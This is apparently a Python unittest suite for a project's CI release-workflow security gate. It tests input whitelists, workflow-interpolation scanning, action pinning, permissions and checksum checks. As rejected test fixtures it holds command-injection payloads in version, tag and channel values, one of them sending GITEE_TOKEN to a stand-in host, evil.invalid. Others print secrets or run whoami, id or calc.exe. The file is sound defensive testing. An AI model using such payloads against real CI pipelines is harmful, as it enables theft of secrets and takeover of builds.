"""Unit & execution tests for Release CI workflow security and CTest target coverage."""

from __future__ import annotations

import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
TOOLS_DIR = REPO_ROOT / "tools"
if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

import check_release_workflows as gate


class ReleaseWorkflowStaticGateTests(unittest.TestCase):
    def test_all_repo_workflows_pass_security_and_ctest_gate(self) -> None:
        passed, errors = gate.run_all_checks(REPO_ROOT)
        self.assertTrue(passed, msg="\n".join(errors))

    def test_cli_returns_zero_on_repo(self) -> None:
        rc = gate.main(["--repo-root", str(REPO_ROOT)])
        self.assertEqual(rc, 0)

    def test_cmake_ctest_targets_are_all_parsed_and_covered(self) -> None:
        cmake_path = REPO_ROOT / "Cpp" / "island-core" / "CMakeLists.txt"
        info = gate.parse_cmake_ctest_targets(cmake_path.read_text(encoding="utf-8"))
        self.assertGreaterEqual(len(info.test_targets), 20)
        self.assertIn("lyrics", info.test_targets)
        self.assertIn("updater_security", info.test_targets)
        self.assertIn("telemetry_policy", info.test_targets)
        self.assertIn("wic_decode_guard", info.test_targets)
        self.assertFalse(info.excluded_from_all)

        release_wf = gate.load_workflow_yaml(
            REPO_ROOT / ".github" / "workflows" / "windows-cpp-release.yml"
        )
        self.assertEqual(
            gate.verify_workflow_ctest_coverage(
                "windows-cpp-release.yml", release_wf, info
            ),
            [],
        )

    def test_rejects_inline_interpolation_in_run_script(self) -> None:
        unsafe_cases = [
            ("inputs.version", "$version='${{ inputs.version }}'"),
            ("github.ref_name", "$version='${{ github.ref_name }}'.TrimStart('v')"),
            ("inputs.channels", "$extra=@('--channels', '${{ inputs.channels }}')"),
            ("inputs.replace", "if('${{ inputs.replace }}' -eq 'true') { }"),
            (
                "inputs.replace_existing",
                "if('${{ inputs.replace_existing }}' -eq 'true') { }",
            ),
        ]
        for label, run_snippet in unsafe_cases:
            with self.subTest(expr=label):
                fake_wf = {
                    "jobs": {
                        "release": {
                            "steps": [
                                {
                                    "name": f"Unsafe {label}",
                                    "run": run_snippet,
                                }
                            ]
                        }
                    }
                }
                errors = gate.scan_workflow_run_interpolations("synthetic.yml", fake_wf)
                self.assertEqual(len(errors), 1)
                self.assertIn(label, errors[0])

    def test_rejects_hardcoded_partial_target_list_omitting_ctest_targets(self) -> None:
        cmake_path = REPO_ROOT / "Cpp" / "island-core" / "CMakeLists.txt"
        info = gate.parse_cmake_ctest_targets(cmake_path.read_text(encoding="utf-8"))

        # Simulate the historical bug where only 4 test executables were passed to --target.
        regressed_wf = {
            "jobs": {
                "release": {
                    "steps": [
                        {
                            "name": "Build C++23 and run CTest",
                            "run": (
                                "cmake -S $cpp -B $bld -A x64\n"
                                "cmake --build $bld --config Release --target "
                                "LyricIsland DotIsle.Updater dotisle_core dotisle_desktop "
                                "lyrics_test activity_test persistent_test idle_and_taskbar_test\n"
                                "ctest --test-dir $bld -C Release --output-on-failure\n"
                            ),
                        }
                    ]
                }
            }
        }
        errors = gate.verify_workflow_ctest_coverage(
            "windows-cpp-release.yml", regressed_wf, info
        )
        self.assertEqual(len(errors), 1)
        self.assertIn("media_fallback_test", errors[0])
        self.assertIn("ai_session_test", errors[0])
        self.assertIn("desktop_widgets_42_test", errors[0])

    def test_rejects_exclude_from_all_ctest_target_even_on_full_build(self) -> None:
        cmake_text = """
        add_executable(sample_test EXCLUDE_FROM_ALL tests/sample.cpp)
        add_test(NAME sample COMMAND sample_test)
        """
        info = gate.parse_cmake_ctest_targets(cmake_text)
        full_build_wf = {
            "jobs": {
                "release": {
                    "steps": [
                        {
                            "name": "Build all and run CTest",
                            "run": (
                                "cmake --build $bld --config Release --parallel\n"
                                "ctest --test-dir $bld -C Release --output-on-failure\n"
                            ),
                        }
                    ]
                }
            }
        }
        errors = gate.verify_workflow_ctest_coverage(
            "synthetic.yml", full_build_wf, info
        )
        self.assertEqual(len(errors), 1)
        self.assertIn("sample_test", errors[0])


class ReleaseInputWhitelistTests(unittest.TestCase):
    def test_valid_versions_and_tags_pass(self) -> None:
        for version in ("5.5.9", "5.6.4", "6.0.0", "5.6.4-rc1", "10.20.30-rc12"):
            with self.subTest(version=version):
                self.assertTrue(gate.is_valid_release_version(version))
                self.assertTrue(gate.is_valid_release_tag(f"v{version}"))

    def test_malicious_and_invalid_versions_rejected(self) -> None:
        bad_versions = [
            "",
            "v5.6.4",
            "5.6",
            "5.6.4-rc0",
            "5.6.4-RC1",
            "5.6.4\n",
            "5.6.4\nMIRROR=no",
            "5.6.4\r\nPWN=1",
            "5.6.4'; Invoke-WebRequest https://evil.invalid/?t=$env:GITEE_TOKEN; '",
            "5.6.4$(whoami)",
            "5.6.4; calc.exe",
            "5.6.4 --replace",
            "../5.6.4",
        ]
        for payload in bad_versions:
            with self.subTest(payload=payload):
                self.assertFalse(gate.is_valid_release_version(payload))

    def test_malicious_and_invalid_tags_rejected(self) -> None:
        bad_tags = [
            "",
            "5.6.4",
            "vv5.6.4",
            "V5.6.4",
            "v5.6.4-rc0",
            "v5.6.4\n",
            "v5.6.4'; Write-Host $env:GITEE_TOKEN; '",
            "v5.6.4$(id)",
            "main",
        ]
        for payload in bad_tags:
            with self.subTest(payload=payload):
                self.assertFalse(gate.is_valid_release_tag(payload))

    def test_channels_and_bool_whitelists(self) -> None:
        for valid_ch in ("gitee", "gitcode", "gitee,gitcode", "gitcode,gitee"):
            with self.subTest(channels=valid_ch):
                self.assertTrue(gate.is_valid_release_channels(valid_ch))

        bad_channels = [
            "",
            "github",
            "gitee, github",
            "gitee,gitcode\n",
            "gitee'; $env:GITEE_TOKEN | Out-File pwn.txt; '",
            "gitee,gitcode --dry-run",
            "GITEE",
        ]
        for payload in bad_channels:
            with self.subTest(channels=payload):
                self.assertFalse(gate.is_valid_release_channels(payload))

        for valid_bool in ("", "true", "false"):
            self.assertTrue(gate.is_valid_bool_input(valid_bool))

        for bad_bool in ("True", "FALSE", "1", "true\n", "true'; Write-Host $env:GH_TOKEN; '"):
            with self.subTest(bool_val=bad_bool):
                self.assertFalse(gate.is_valid_bool_input(bad_bool))


@unittest.skipUnless(shutil.which("pwsh"), "pwsh is required for PowerShell execution tests")
class ReleaseWorkflowPowerShellExecutionTests(unittest.TestCase):
    def _extract_step_run(self, workflow_file: str, job_id: str, step_name: str) -> str:
        data = gate.load_workflow_yaml(REPO_ROOT / ".github" / "workflows" / workflow_file)
        step = gate._find_step(data, job_id, step_name)
        self.assertIsNotNone(step, msg=f"Missing step {step_name} in {workflow_file}")
        assert step is not None
        return str(step["run"])

    def _run_pwsh(
        self, script: str, extra_env: dict[str, str]
    ) -> subprocess.CompletedProcess[str]:
        env = os.environ.copy()
        env.update(extra_env)
        return subprocess.run(
            ["pwsh", "-NoProfile", "-NonInteractive", "-Command", script],
            env=env,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=30,
            check=False,
        )

    def test_windows_cpp_release_version_step_accepts_valid_input_and_tag(self) -> None:
        script = self._extract_step_run(
            "windows-cpp-release.yml",
            "release",
            "Resolve release version and mirror availability",
        )
        with tempfile.TemporaryDirectory(prefix="dotisle-pwsh-valid-") as tmp:
            tmp_dir = Path(tmp)
            env_file = tmp_dir / "github_env.txt"
            out_file = tmp_dir / "github_output.txt"

            # 1. Valid workflow_dispatch input version (RC)
            res = self._run_pwsh(
                script,
                {
                    "RELEASE_INPUT_VERSION": "5.6.4-rc2",
                    "RELEASE_REF_NAME": "main",
                    "GITEE_TOKEN": "dummy-token",
                    "GITCODE_TOKEN": "",
                    "GITHUB_ENV": str(env_file),
                    "GITHUB_OUTPUT": str(out_file),
                },
            )
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            env_text = env_file.read_text(encoding="utf-8")
            self.assertIn("VERSION=5.6.4-rc2", env_text)
            self.assertIn("PRERELEASE=true", env_text)
            self.assertIn("MIRROR=yes", out_file.read_text(encoding="utf-8"))

            # 2. Valid tag push (empty input version, v-prefixed ref_name)
            env_file.unlink()
            out_file.unlink()
            res2 = self._run_pwsh(
                script,
                {
                    "RELEASE_INPUT_VERSION": "",
                    "RELEASE_REF_NAME": "v5.6.4",
                    "GITEE_TOKEN": "",
                    "GITCODE_TOKEN": "",
                    "GITHUB_ENV": str(env_file),
                    "GITHUB_OUTPUT": str(out_file),
                },
            )
            self.assertEqual(res2.returncode, 0, msg=res2.stderr)
            env_text2 = env_file.read_text(encoding="utf-8")
            self.assertIn("VERSION=5.6.4", env_text2)
            self.assertIn("PRERELEASE=false", env_text2)
            self.assertIn("MIRROR=no", out_file.read_text(encoding="utf-8"))

    def test_windows_cpp_release_version_step_blocks_injection_payloads(self) -> None:
        script = self._extract_step_run(
            "windows-cpp-release.yml",
            "release",
            "Resolve release version and mirror availability",
        )
        with tempfile.TemporaryDirectory(prefix="dotisle-pwsh-inject-") as tmp:
            tmp_dir = Path(tmp)
            sentinel = tmp_dir / "pwned.txt"
            env_file = tmp_dir / "github_env.txt"
            out_file = tmp_dir / "github_output.txt"

            payloads = [
                (
                    f"5.6.4'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                    "main",
                ),
                (
                    "",
                    f"v5.6.4'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                ),
                ("5.6.4\nPWNED=1", "main"),
                ("", "v5.6.4\nPWNED=1"),
                ("", "vv5.6.4"),
            ]
            for input_ver, ref_name in payloads:
                with self.subTest(input_ver=input_ver, ref_name=ref_name):
                    res = self._run_pwsh(
                        script,
                        {
                            "RELEASE_INPUT_VERSION": input_ver,
                            "RELEASE_REF_NAME": ref_name,
                            "GITEE_TOKEN": "secret-gitee",
                            "GITCODE_TOKEN": "secret-gitcode",
                            "GITHUB_ENV": str(env_file),
                            "GITHUB_OUTPUT": str(out_file),
                        },
                    )
                    self.assertNotEqual(res.returncode, 0)
                    self.assertFalse(sentinel.exists(), "Injection payload executed!")
                    self.assertFalse(env_file.exists(), "GITHUB_ENV should not be written")

    def test_publish_release_mirrors_blocks_channel_and_replace_injection(self) -> None:
        version_script = self._extract_step_run(
            "publish-release-mirrors.yml", "prepare", "Resolve release version"
        )
        publish_script = self._extract_step_run(
            "publish-release-mirrors.yml",
            "mirror-gitee",
            "Publish to Gitee mirror",
        )
        with tempfile.TemporaryDirectory(prefix="dotisle-mirror-inject-") as tmp:
            tmp_dir = Path(tmp)
            sentinel = tmp_dir / "pwned.txt"
            env_file = tmp_dir / "github_env.txt"
            out_file = tmp_dir / "github_output.txt"

            res_ver = self._run_pwsh(
                version_script,
                {
                    "RELEASE_INPUT_VERSION": f"5.6.4'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                    "RELEASE_CHANNELS": "gitee,gitcode",
                    "REPLACE_EXISTING": "false",
                    "GITHUB_ENV": str(env_file),
                    "GITHUB_OUTPUT": str(out_file),
                },
            )
            self.assertNotEqual(res_ver.returncode, 0)
            self.assertFalse(sentinel.exists())

            res_ch = self._run_pwsh(
                version_script,
                {
                    "RELEASE_INPUT_VERSION": "5.6.4",
                    "RELEASE_CHANNELS": f"gitee'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                    "REPLACE_EXISTING": "false",
                    "GITHUB_ENV": str(env_file),
                    "GITHUB_OUTPUT": str(out_file),
                },
            )
            self.assertNotEqual(res_ch.returncode, 0)
            self.assertFalse(sentinel.exists())

            res_rep = self._run_pwsh(
                publish_script,
                {
                    "VERSION": "5.6.4",
                    "REPLACE_EXISTING": f"true'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                    "GITEE_TOKEN": "secret-gitee",
                },
            )
            self.assertNotEqual(res_rep.returncode, 0)
            self.assertFalse(sentinel.exists())

    def test_publish_release_mirrors_rejects_rc_and_exports_prerelease(self) -> None:
        version_script = self._extract_step_run(
            "publish-release-mirrors.yml", "prepare", "Resolve release version"
        )
        guard_script = self._extract_step_run(
            "publish-release-mirrors.yml",
            "prepare",
            "Enforce RC prerelease guard for domestic mirrors",
        )
        gitee_script = self._extract_step_run(
            "publish-release-mirrors.yml",
            "mirror-gitee",
            "Publish to Gitee mirror",
        )
        gitcode_script = self._extract_step_run(
            "publish-release-mirrors.yml",
            "mirror-gitcode",
            "Publish to GitCode mirror",
        )
        with tempfile.TemporaryDirectory(prefix="dotisle-mirror-rc-") as tmp:
            env_file = Path(tmp) / "github_env.txt"
            out_file = Path(tmp) / "github_output.txt"
            res_ver = self._run_pwsh(
                version_script,
                {
                    "RELEASE_INPUT_VERSION": "5.6.4-rc2",
                    "RELEASE_CHANNELS": "gitee,gitcode",
                    "REPLACE_EXISTING": "false",
                    "GITHUB_ENV": str(env_file),
                    "GITHUB_OUTPUT": str(out_file),
                },
            )
            self.assertEqual(res_ver.returncode, 0, msg=res_ver.stderr)
            env_text = env_file.read_text(encoding="utf-8")
            self.assertIn("VERSION=5.6.4-rc2", env_text)
            self.assertIn("PRERELEASE=true", env_text)
            out_text = out_file.read_text(encoding="utf-8")
            self.assertIn("RUN_GITEE=false", out_text)
            self.assertIn("RUN_GITCODE=false", out_text)

            res_guard = self._run_pwsh(guard_script, {"VERSION": "5.6.4-rc2"})
            self.assertNotEqual(res_guard.returncode, 0)
            self.assertIn("RC", res_guard.stderr + res_guard.stdout)

            for script in (gitee_script, gitcode_script):
                res_rc = self._run_pwsh(
                    script,
                    {
                        "VERSION": "5.6.4-rc2",
                        "REPLACE_EXISTING": "false",
                        "GITEE_TOKEN": "secret-gitee",
                        "GITCODE_TOKEN": "secret-gitcode",
                    },
                )
                self.assertNotEqual(res_rc.returncode, 0)
                self.assertIn("RC", res_rc.stderr + res_rc.stdout)


class WorkflowHygieneAndPermissionsTests(unittest.TestCase):
    def test_all_workflows_enforce_least_privilege_top_level_permissions(self) -> None:
        workflows_dir = REPO_ROOT / ".github" / "workflows"
        wf_files = sorted(workflows_dir.glob("*.yml"))
        self.assertEqual(
            [p.name for p in wf_files],
            [
                "ci.yml",
                "pr-gate.yml",
                "publish-release-mirrors.yml",
                "windows-cpp-release.yml",
            ],
        )
        self.assertFalse((workflows_dir / "publish-verified-windows.yml").exists())
        self.assertFalse((workflows_dir / "repair-updater.yml").exists())

        for wf_path in wf_files:
            with self.subTest(workflow=wf_path.name):
                data = gate.load_workflow_yaml(wf_path)
                top_perms = data.get("permissions")
                self.assertIsInstance(top_perms, dict)
                self.assertEqual(top_perms.get("contents"), "read")
                self.assertNotIn("write", top_perms.values())

        mirrors_wf = gate.load_workflow_yaml(workflows_dir / "publish-release-mirrors.yml")
        self.assertEqual(
            mirrors_wf["jobs"]["prepare"]["permissions"].get("contents"), "write"
        )
        for mirror_job in ("mirror-gitee", "mirror-gitcode", "mirrors-summary"):
            self.assertIn(mirror_job, mirrors_wf["jobs"])
            self.assertEqual(
                mirrors_wf["jobs"][mirror_job]["permissions"].get("contents"), "read"
            )

        cpp_rel = gate.load_workflow_yaml(workflows_dir / "windows-cpp-release.yml")
        self.assertIn("build", cpp_rel["jobs"])
        self.assertIn("release", cpp_rel["jobs"])
        build_perms = cpp_rel["jobs"]["build"].get("permissions", {})
        self.assertEqual(build_perms.get("contents"), "read")
        self.assertEqual(build_perms.get("id-token"), "write")
        self.assertEqual(build_perms.get("attestations"), "write")
        self.assertEqual(
            cpp_rel["jobs"]["release"].get("permissions", {}).get("contents"), "write"
        )
        release_needs = cpp_rel["jobs"]["release"].get("needs")
        if isinstance(release_needs, str):
            self.assertEqual(release_needs, "build")
        else:
            self.assertIn("build", release_needs)
        self.assertIn("!inputs.verify_only", str(cpp_rel["jobs"]["release"].get("if", "")))

    def test_ci_workflow_triggers_on_main_push_syncs_template_and_parses_cmake_version(
        self,
    ) -> None:
        ci_path = REPO_ROOT / ".github" / "workflows" / "ci.yml"
        tpl_path = REPO_ROOT / "tools" / "ci-templates" / "ci.yml"
        self.assertEqual(
            ci_path.read_text(encoding="utf-8"),
            tpl_path.read_text(encoding="utf-8"),
            "ci.yml and tools/ci-templates/ci.yml must stay strictly synchronized",
        )
        pr_gate_path = REPO_ROOT / ".github" / "workflows" / "pr-gate.yml"
        pr_gate_tpl = REPO_ROOT / "tools" / "ci-templates" / "pr-gate.yml"
        self.assertEqual(
            pr_gate_path.read_text(encoding="utf-8"),
            pr_gate_tpl.read_text(encoding="utf-8"),
            "pr-gate.yml and tools/ci-templates/pr-gate.yml must stay strictly synchronized",
        )

        ci_data = gate.load_workflow_yaml(ci_path)
        triggers = ci_data.get("on") or ci_data.get(True) or {}
        self.assertIn("pull_request", triggers)
        self.assertIn("push", triggers)
        self.assertIn("main", triggers["pull_request"].get("branches", []))
        self.assertIn("main", triggers["push"].get("branches", []))

        e2e_job = ci_data["jobs"]["windows-full-e2e-gate"]
        e2e_steps = e2e_job.get("steps") or []
        resolve_step = gate._find_step(
            ci_data, "windows-full-e2e-gate", "Resolve DotIsle version from CMakeLists.txt"
        )
        self.assertIsNotNone(resolve_step)
        assert resolve_step is not None
        resolve_run = str(resolve_step.get("run") or "")
        self.assertIn("Cpp/island-core/CMakeLists.txt", resolve_run)
        self.assertIn("DOTISLE_VERSION=", resolve_run)

        for step in e2e_steps:
            run_script = str(step.get("run") or "")
            self.assertIsNone(
                re.search(r"""--version\s+["']?5\.6\.\d+["']?|\$ver\s*=\s*['"]5\.6\.\d+['"]""", run_script),
                f"Hardcoded version found in E2E step {step.get('name')!r}",
            )

        cmake_text = (REPO_ROOT / "Cpp" / "island-core" / "CMakeLists.txt").read_text(
            encoding="utf-8"
        )
        match = re.search(r"project\(\s*island_core\s+VERSION\s+(\d+\.\d+\.\d+)\b", cmake_text)
        self.assertIsNotNone(match, "Failed to parse version from CMakeLists.txt")
        assert match is not None
        self.assertTrue(gate.is_valid_release_version(match.group(1)))

    def test_windows_workflows_configure_dependency_and_toolchain_caches(self) -> None:
        ci_data = gate.load_workflow_yaml(REPO_ROOT / ".github" / "workflows" / "ci.yml")
        rel_data = gate.load_workflow_yaml(
            REPO_ROOT / ".github" / "workflows" / "windows-cpp-release.yml"
        )

        def cache_steps(data: dict, job_id: str) -> list[dict]:
            return [
                s
                for s in (data["jobs"][job_id].get("steps") or [])
                if isinstance(s, dict) and str(s.get("uses") or "").startswith("actions/cache@")
            ]

        lint_caches = cache_steps(ci_data, "lint-and-python-tests")
        self.assertGreaterEqual(len(lint_caches), 1)
        self.assertTrue(
            any("pip-cache" in str(s.get("with", {}).get("path", "")) for s in lint_caches)
        )

        for job_id in ("go-test-and-build", "windows-full-e2e-gate"):
            go_caches = cache_steps(ci_data, job_id)
            paths = "\n".join(str(s.get("with", {}).get("path", "")) for s in go_caches)
            self.assertIn("go-toolchain/go1.27.3", paths)
            self.assertIn("go-pkg-mod", paths)
            self.assertIn("go-build", paths)

        rel_caches = cache_steps(rel_data, "build")
        rel_paths = "\n".join(str(s.get("with", {}).get("path", "")) for s in rel_caches)
        self.assertIn("go-toolchain/go1.27.3", rel_paths)
        self.assertIn("go-pkg-mod", rel_paths)
        self.assertIn("go-build", rel_paths)
        self.assertIn("inno", rel_paths)

    def test_release_workflow_artifact_uploads_narrowed_and_version_fallback_present(
        self,
    ) -> None:
        workflows_dir = REPO_ROOT / ".github" / "workflows"
        cpp_rel = gate.load_workflow_yaml(workflows_dir / "windows-cpp-release.yml")

        upload_steps: list[tuple[str, dict]] = []
        for job_id, job in cpp_rel["jobs"].items():
            for step in job.get("steps") or []:
                if isinstance(step, dict) and str(step.get("uses") or "").startswith(
                    "actions/upload-artifact@"
                ):
                    upload_steps.append((job_id, step))

        self.assertGreaterEqual(len(upload_steps), 2)
        for job_id, step in upload_steps:
            with_cfg = step.get("with") or {}
            name = str(with_cfg.get("name") or "")
            path = str(with_cfg.get("path") or "")
            self.assertIn("|| 'unresolved'", name, f"{job_id} upload missing version fallback")
            self.assertNotIn("validation/**", path, f"{job_id} must not upload entire validation/")
            self.assertNotRegex(path, r"(?m)^\s*validation/?\s*$")

        build_upload_path = str(upload_steps[0][1]["with"]["path"])
        self.assertIn("validation/e2e-cpp-report.json", build_upload_path)

    def test_windows_cpp_release_configures_slsa_build_provenance_attestation(self) -> None:
        cpp_rel = gate.load_workflow_yaml(
            REPO_ROOT / ".github" / "workflows" / "windows-cpp-release.yml"
        )
        self.assertEqual(
            gate.validate_release_provenance("windows-cpp-release.yml", cpp_rel),
            [],
        )
        attest_step = gate._find_step(
            cpp_rel, "build", "Generate SLSA build provenance attestations"
        )
        self.assertIsNotNone(attest_step)
        assert attest_step is not None
        self.assertIn("!inputs.verify_only", str(attest_step.get("if", "")))

        # Negative: missing OIDC/attestation permissions and missing step must fail
        broken_wf = {
            "jobs": {
                "build": {
                    "permissions": {"contents": "write"},
                    "steps": [{"name": "Build", "run": "echo ok"}],
                }
            }
        }
        errors = gate.validate_release_provenance("windows-cpp-release.yml", broken_wf)
        joined = "\n".join(errors)
        self.assertIn("contents", joined)
        self.assertIn("id-token", joined)
        self.assertIn("attestations", joined)
        self.assertIn("attest-build-provenance", joined)

        # Negative: missing .exe subject glob must fail
        partial_wf = {
            "jobs": {
                "build": {
                    "permissions": {
                        "contents": "read",
                        "id-token": "write",
                        "attestations": "write",
                    },
                    "steps": [
                        {
                            "name": "Attest",
                            "uses": "actions/attest-build-provenance@v2",
                            "with": {"subject-path": "publish/public-release/*.zip"},
                        }
                    ],
                }
            }
        }
        partial_errors = gate.validate_release_provenance("windows-cpp-release.yml", partial_wf)
        partial_joined = "\n".join(partial_errors)
        self.assertIn("*.7z", partial_joined)
        self.assertIn("*.exe", partial_joined)

    def test_workflow_script_references_gate_rejects_deleted_scripts(self) -> None:
        stale_wf = {
            "jobs": {
                "publish": {
                    "steps": [
                        {
                            "name": "Legacy verify",
                            "run": (
                                "python build/restore_release_transfer.py --foo bar\n"
                                "python build/verify_prebuilt_release.py --baz qux\n"
                            ),
                        }
                    ]
                }
            }
        }
        errors = gate.verify_workflow_script_references(
            "publish-verified-windows.yml", stale_wf, REPO_ROOT
        )
        self.assertEqual(len(errors), 2)
        self.assertIn("build/restore_release_transfer.py", errors[0])
        self.assertIn("build/verify_prebuilt_release.py", errors[1])

    def test_all_workflow_actions_are_pinned_to_40_char_commit_sha(self) -> None:
        workflows_dir = REPO_ROOT / ".github" / "workflows"
        total_pinned = 0
        for wf_path in sorted(workflows_dir.glob("*.yml")):
            data = gate.load_workflow_yaml(wf_path)
            self.assertEqual(
                gate.validate_action_sha_pinning(wf_path.name, data),
                [],
                f"{wf_path.name} contains unpinned actions",
            )
            for job in (data.get("jobs") or {}).values():
                for step in (job.get("steps") or []):
                    if isinstance(step, dict) and isinstance(step.get("uses"), str):
                        total_pinned += 1
        self.assertGreaterEqual(total_pinned, 35)

        unpinned_wf = {
            "jobs": {
                "build": {
                    "steps": [
                        {"name": "Tag ref", "uses": "actions/checkout@v4"},
                        {"name": "Branch ref", "uses": "actions/setup-python@main"},
                        {"name": "Short SHA", "uses": "actions/cache@0057852b"},
                        {
                            "name": "Uppercase SHA",
                            "uses": "actions/upload-artifact@EA165F8D65B6E75B540449E92B4886F43607FA02",
                        },
                        {
                            "name": "Pinned SHA",
                            "uses": "actions/checkout@11d5960a326750d5838078e36cf38b85af677262",
                        },
                    ]
                }
            }
        }
        errors = gate.validate_action_sha_pinning("synthetic.yml", unpinned_wf)
        self.assertEqual(len(errors), 4)

    def test_publish_release_mirrors_rc_guard_and_updated_default_version(self) -> None:
        mirrors_path = REPO_ROOT / ".github" / "workflows" / "publish-release-mirrors.yml"
        mirrors_data = gate.load_workflow_yaml(mirrors_path)
        self.assertEqual(
            gate.validate_release_rc_guard("publish-release-mirrors.yml", mirrors_data),
            [],
        )
        triggers = mirrors_data.get("on") or mirrors_data.get(True) or {}
        default_ver = str(
            triggers.get("workflow_dispatch", {})
            .get("inputs", {})
            .get("version", {})
            .get("default", "")
        )
        self.assertNotEqual(default_ver, "5.5.7")
        self.assertTrue(gate.is_valid_release_version(default_ver))

        unsafe_mirrors = {
            "jobs": {
                "prepare": {
                    "steps": [
                        {
                            "name": "Resolve release version",
                            "run": '"VERSION=$version" >> $env:GITHUB_ENV',
                        },
                        {
                            "name": "Enforce RC prerelease guard for domestic mirrors",
                            "run": "Write-Host 'no guard'",
                        },
                        {
                            "name": "Publish the GitHub release when it is still a draft",
                            "run": "gh release edit $tag --draft=false --prerelease=false --latest",
                        },
                    ]
                },
                "mirror-gitee": {
                    "steps": [
                        {
                            "name": "Publish to Gitee mirror",
                            "run": "python build/publish_release_channels.py --version $env:VERSION --channels gitee",
                        }
                    ]
                },
                "mirror-gitcode": {
                    "steps": [
                        {
                            "name": "Publish to GitCode mirror",
                            "run": "python build/publish_release_channels.py --version $env:VERSION --channels gitcode",
                        }
                    ]
                },
            }
        }
        errors = gate.validate_release_rc_guard("publish-release-mirrors.yml", unsafe_mirrors)
        self.assertGreaterEqual(len(errors), 5)
        joined = "\n".join(errors)
        self.assertIn("PRERELEASE", joined)
        self.assertIn("-rc", joined)
        self.assertIn("--prerelease=true --latest=false", joined)

    def test_windows_cpp_release_verifies_inno_setup_sha256_and_cache_key(self) -> None:
        rel_path = REPO_ROOT / ".github" / "workflows" / "windows-cpp-release.yml"
        rel_data = gate.load_workflow_yaml(rel_path)
        self.assertEqual(
            gate.validate_inno_setup_checksum("windows-cpp-release.yml", rel_data),
            [],
        )

        broken_inno = {
            "jobs": {
                "build": {
                    "steps": [
                        {
                            "name": "Cache Inno Setup 7.1.0",
                            "with": {"key": "${{ runner.os }}-inno-setup-7.1.0"},
                        },
                        {
                            "name": "Prepare Inno Setup 6/7 and 7-Zip",
                            "run": "Invoke-WebRequest 'https://example.invalid/inno.exe' -OutFile $download",
                        },
                    ]
                }
            }
        }
        errors = gate.validate_inno_setup_checksum("windows-cpp-release.yml", broken_inno)
        self.assertGreaterEqual(len(errors), 3)
        joined = "\n".join(errors)
        self.assertIn("Get-FileHash", joined)
        self.assertIn("SHA-256", joined)
        self.assertIn("cache key", joined)

    def test_shipping_builds_install_verified_skia_and_forbid_silent_fallback(self) -> None:
        workflows_dir = REPO_ROOT / ".github" / "workflows"
        for name, job_id in (
            ("ci.yml", "cpp-release-build-and-test"),
            ("windows-cpp-release.yml", "build"),
        ):
            with self.subTest(workflow=name):
                steps = gate.load_workflow_yaml(workflows_dir / name)["jobs"][job_id]["steps"]
                names = [step.get("name") for step in steps]
                prepare = steps[names.index("Prepare Skia m151")]["run"]
                match = gate.SHA256_HEX_RE.search(prepare)
                self.assertIsNotNone(match)
                self.assertIn("Get-FileHash", prepare)
                cache_key = steps[names.index("Cache Skia m151")]["with"]["key"]
                self.assertIn(match.group(1)[:16], cache_key)

                configure = next(
                    i for i, step in enumerate(steps) if "cmake -S" in str(step.get("run"))
                )
                self.assertGreater(configure, names.index("Prepare Skia m151"))
                self.assertIn("-DDOTISLE_REQUIRE_SKIA=ON", steps[configure]["run"])

    def test_precommit_and_ci_linter_versions_are_pinned_and_full_repo_scanned(self) -> None:
        precommit_path = REPO_ROOT / ".pre-commit-config.yaml"
        ruff_toml_path = REPO_ROOT / "ruff.toml"
        self.assertTrue(precommit_path.is_file())
        self.assertTrue(ruff_toml_path.is_file())

        precommit = gate.load_workflow_yaml(precommit_path)
        repos = precommit.get("repos") or []
        ruff_repo = next(
            (r for r in repos if isinstance(r, dict) and "ruff-pre-commit" in str(r.get("repo", ""))),
            None,
        )
        self.assertIsNotNone(ruff_repo, "Missing ruff-pre-commit repo in .pre-commit-config.yaml")
        assert ruff_repo is not None
        ruff_rev = str(ruff_repo.get("rev") or "")
        self.assertRegex(ruff_rev, r"\Av\d+\.\d+\.\d+\Z")

        ci_data = gate.load_workflow_yaml(REPO_ROOT / ".github" / "workflows" / "ci.yml")
        install_step = gate._find_step(
            ci_data, "lint-and-python-tests", "Install Python lint and YAML tools"
        )
        self.assertIsNotNone(install_step)
        assert install_step is not None
        install_run = str(install_step.get("run") or "")
        expected_ruff_pin = f"ruff=={ruff_rev.lstrip('v')}"
        self.assertIn(expected_ruff_pin, install_run)
        self.assertRegex(install_run, r"pyyaml==\d+\.\d+\.\d+")

        lint_step = gate._find_step(
            ci_data, "lint-and-python-tests", "Python syntax and Ruff lint check (full repository)"
        )
        self.assertIsNotNone(lint_step)
        assert lint_step is not None
        lint_run = str(lint_step.get("run") or "")
        self.assertIn("git ls-files '*.py'", lint_run)
        self.assertIn("ruff check --config ruff.toml .", lint_run)

    def test_gitattributes_locks_cross_platform_sources_to_lf(self) -> None:
        attrs = (REPO_ROOT / ".gitattributes").read_text(encoding="utf-8")
        for pattern in (
            "*.go text eol=lf",
            "*.py text eol=lf",
            "*.c text eol=lf",
            "*.cc text eol=lf",
            "*.cpp text eol=lf",
            "*.h text eol=lf",
            "*.hpp text eol=lf",
            "*.hlsl text eol=lf",
            "CMakeLists.txt text eol=lf",
            "*.cmake text eol=lf",
            "*.yml text eol=lf",
            "*.yaml text eol=lf",
            "*.md text eol=lf",
            "*.json text eol=lf",
            "*.sh text eol=lf",
            "*.bat text eol=crlf",
            "*.cmd text eol=crlf",
            "*.ps1 text eol=crlf",
            "*.png binary",
            "*.ttf binary",
            "Assets/Fonts/HarmonyOS-Sans-LICENSE.txt binary",
            "licenses/HarmonyOS-Sans-LICENSE.txt binary",
        ):
            self.assertIn(pattern, attrs, f"Missing .gitattributes rule: {pattern}")

        git = shutil.which("git")
        if git:
            for rel in (
                "Assets/Fonts/HarmonyOS-Sans-LICENSE.txt",
                "licenses/HarmonyOS-Sans-LICENSE.txt",
            ):
                proc = subprocess.run(
                    [git, "check-attr", "binary", "--", rel],
                    cwd=REPO_ROOT,
                    check=True,
                    capture_output=True,
                    text=True,
                )
                self.assertIn("binary: set", proc.stdout, proc.stdout)

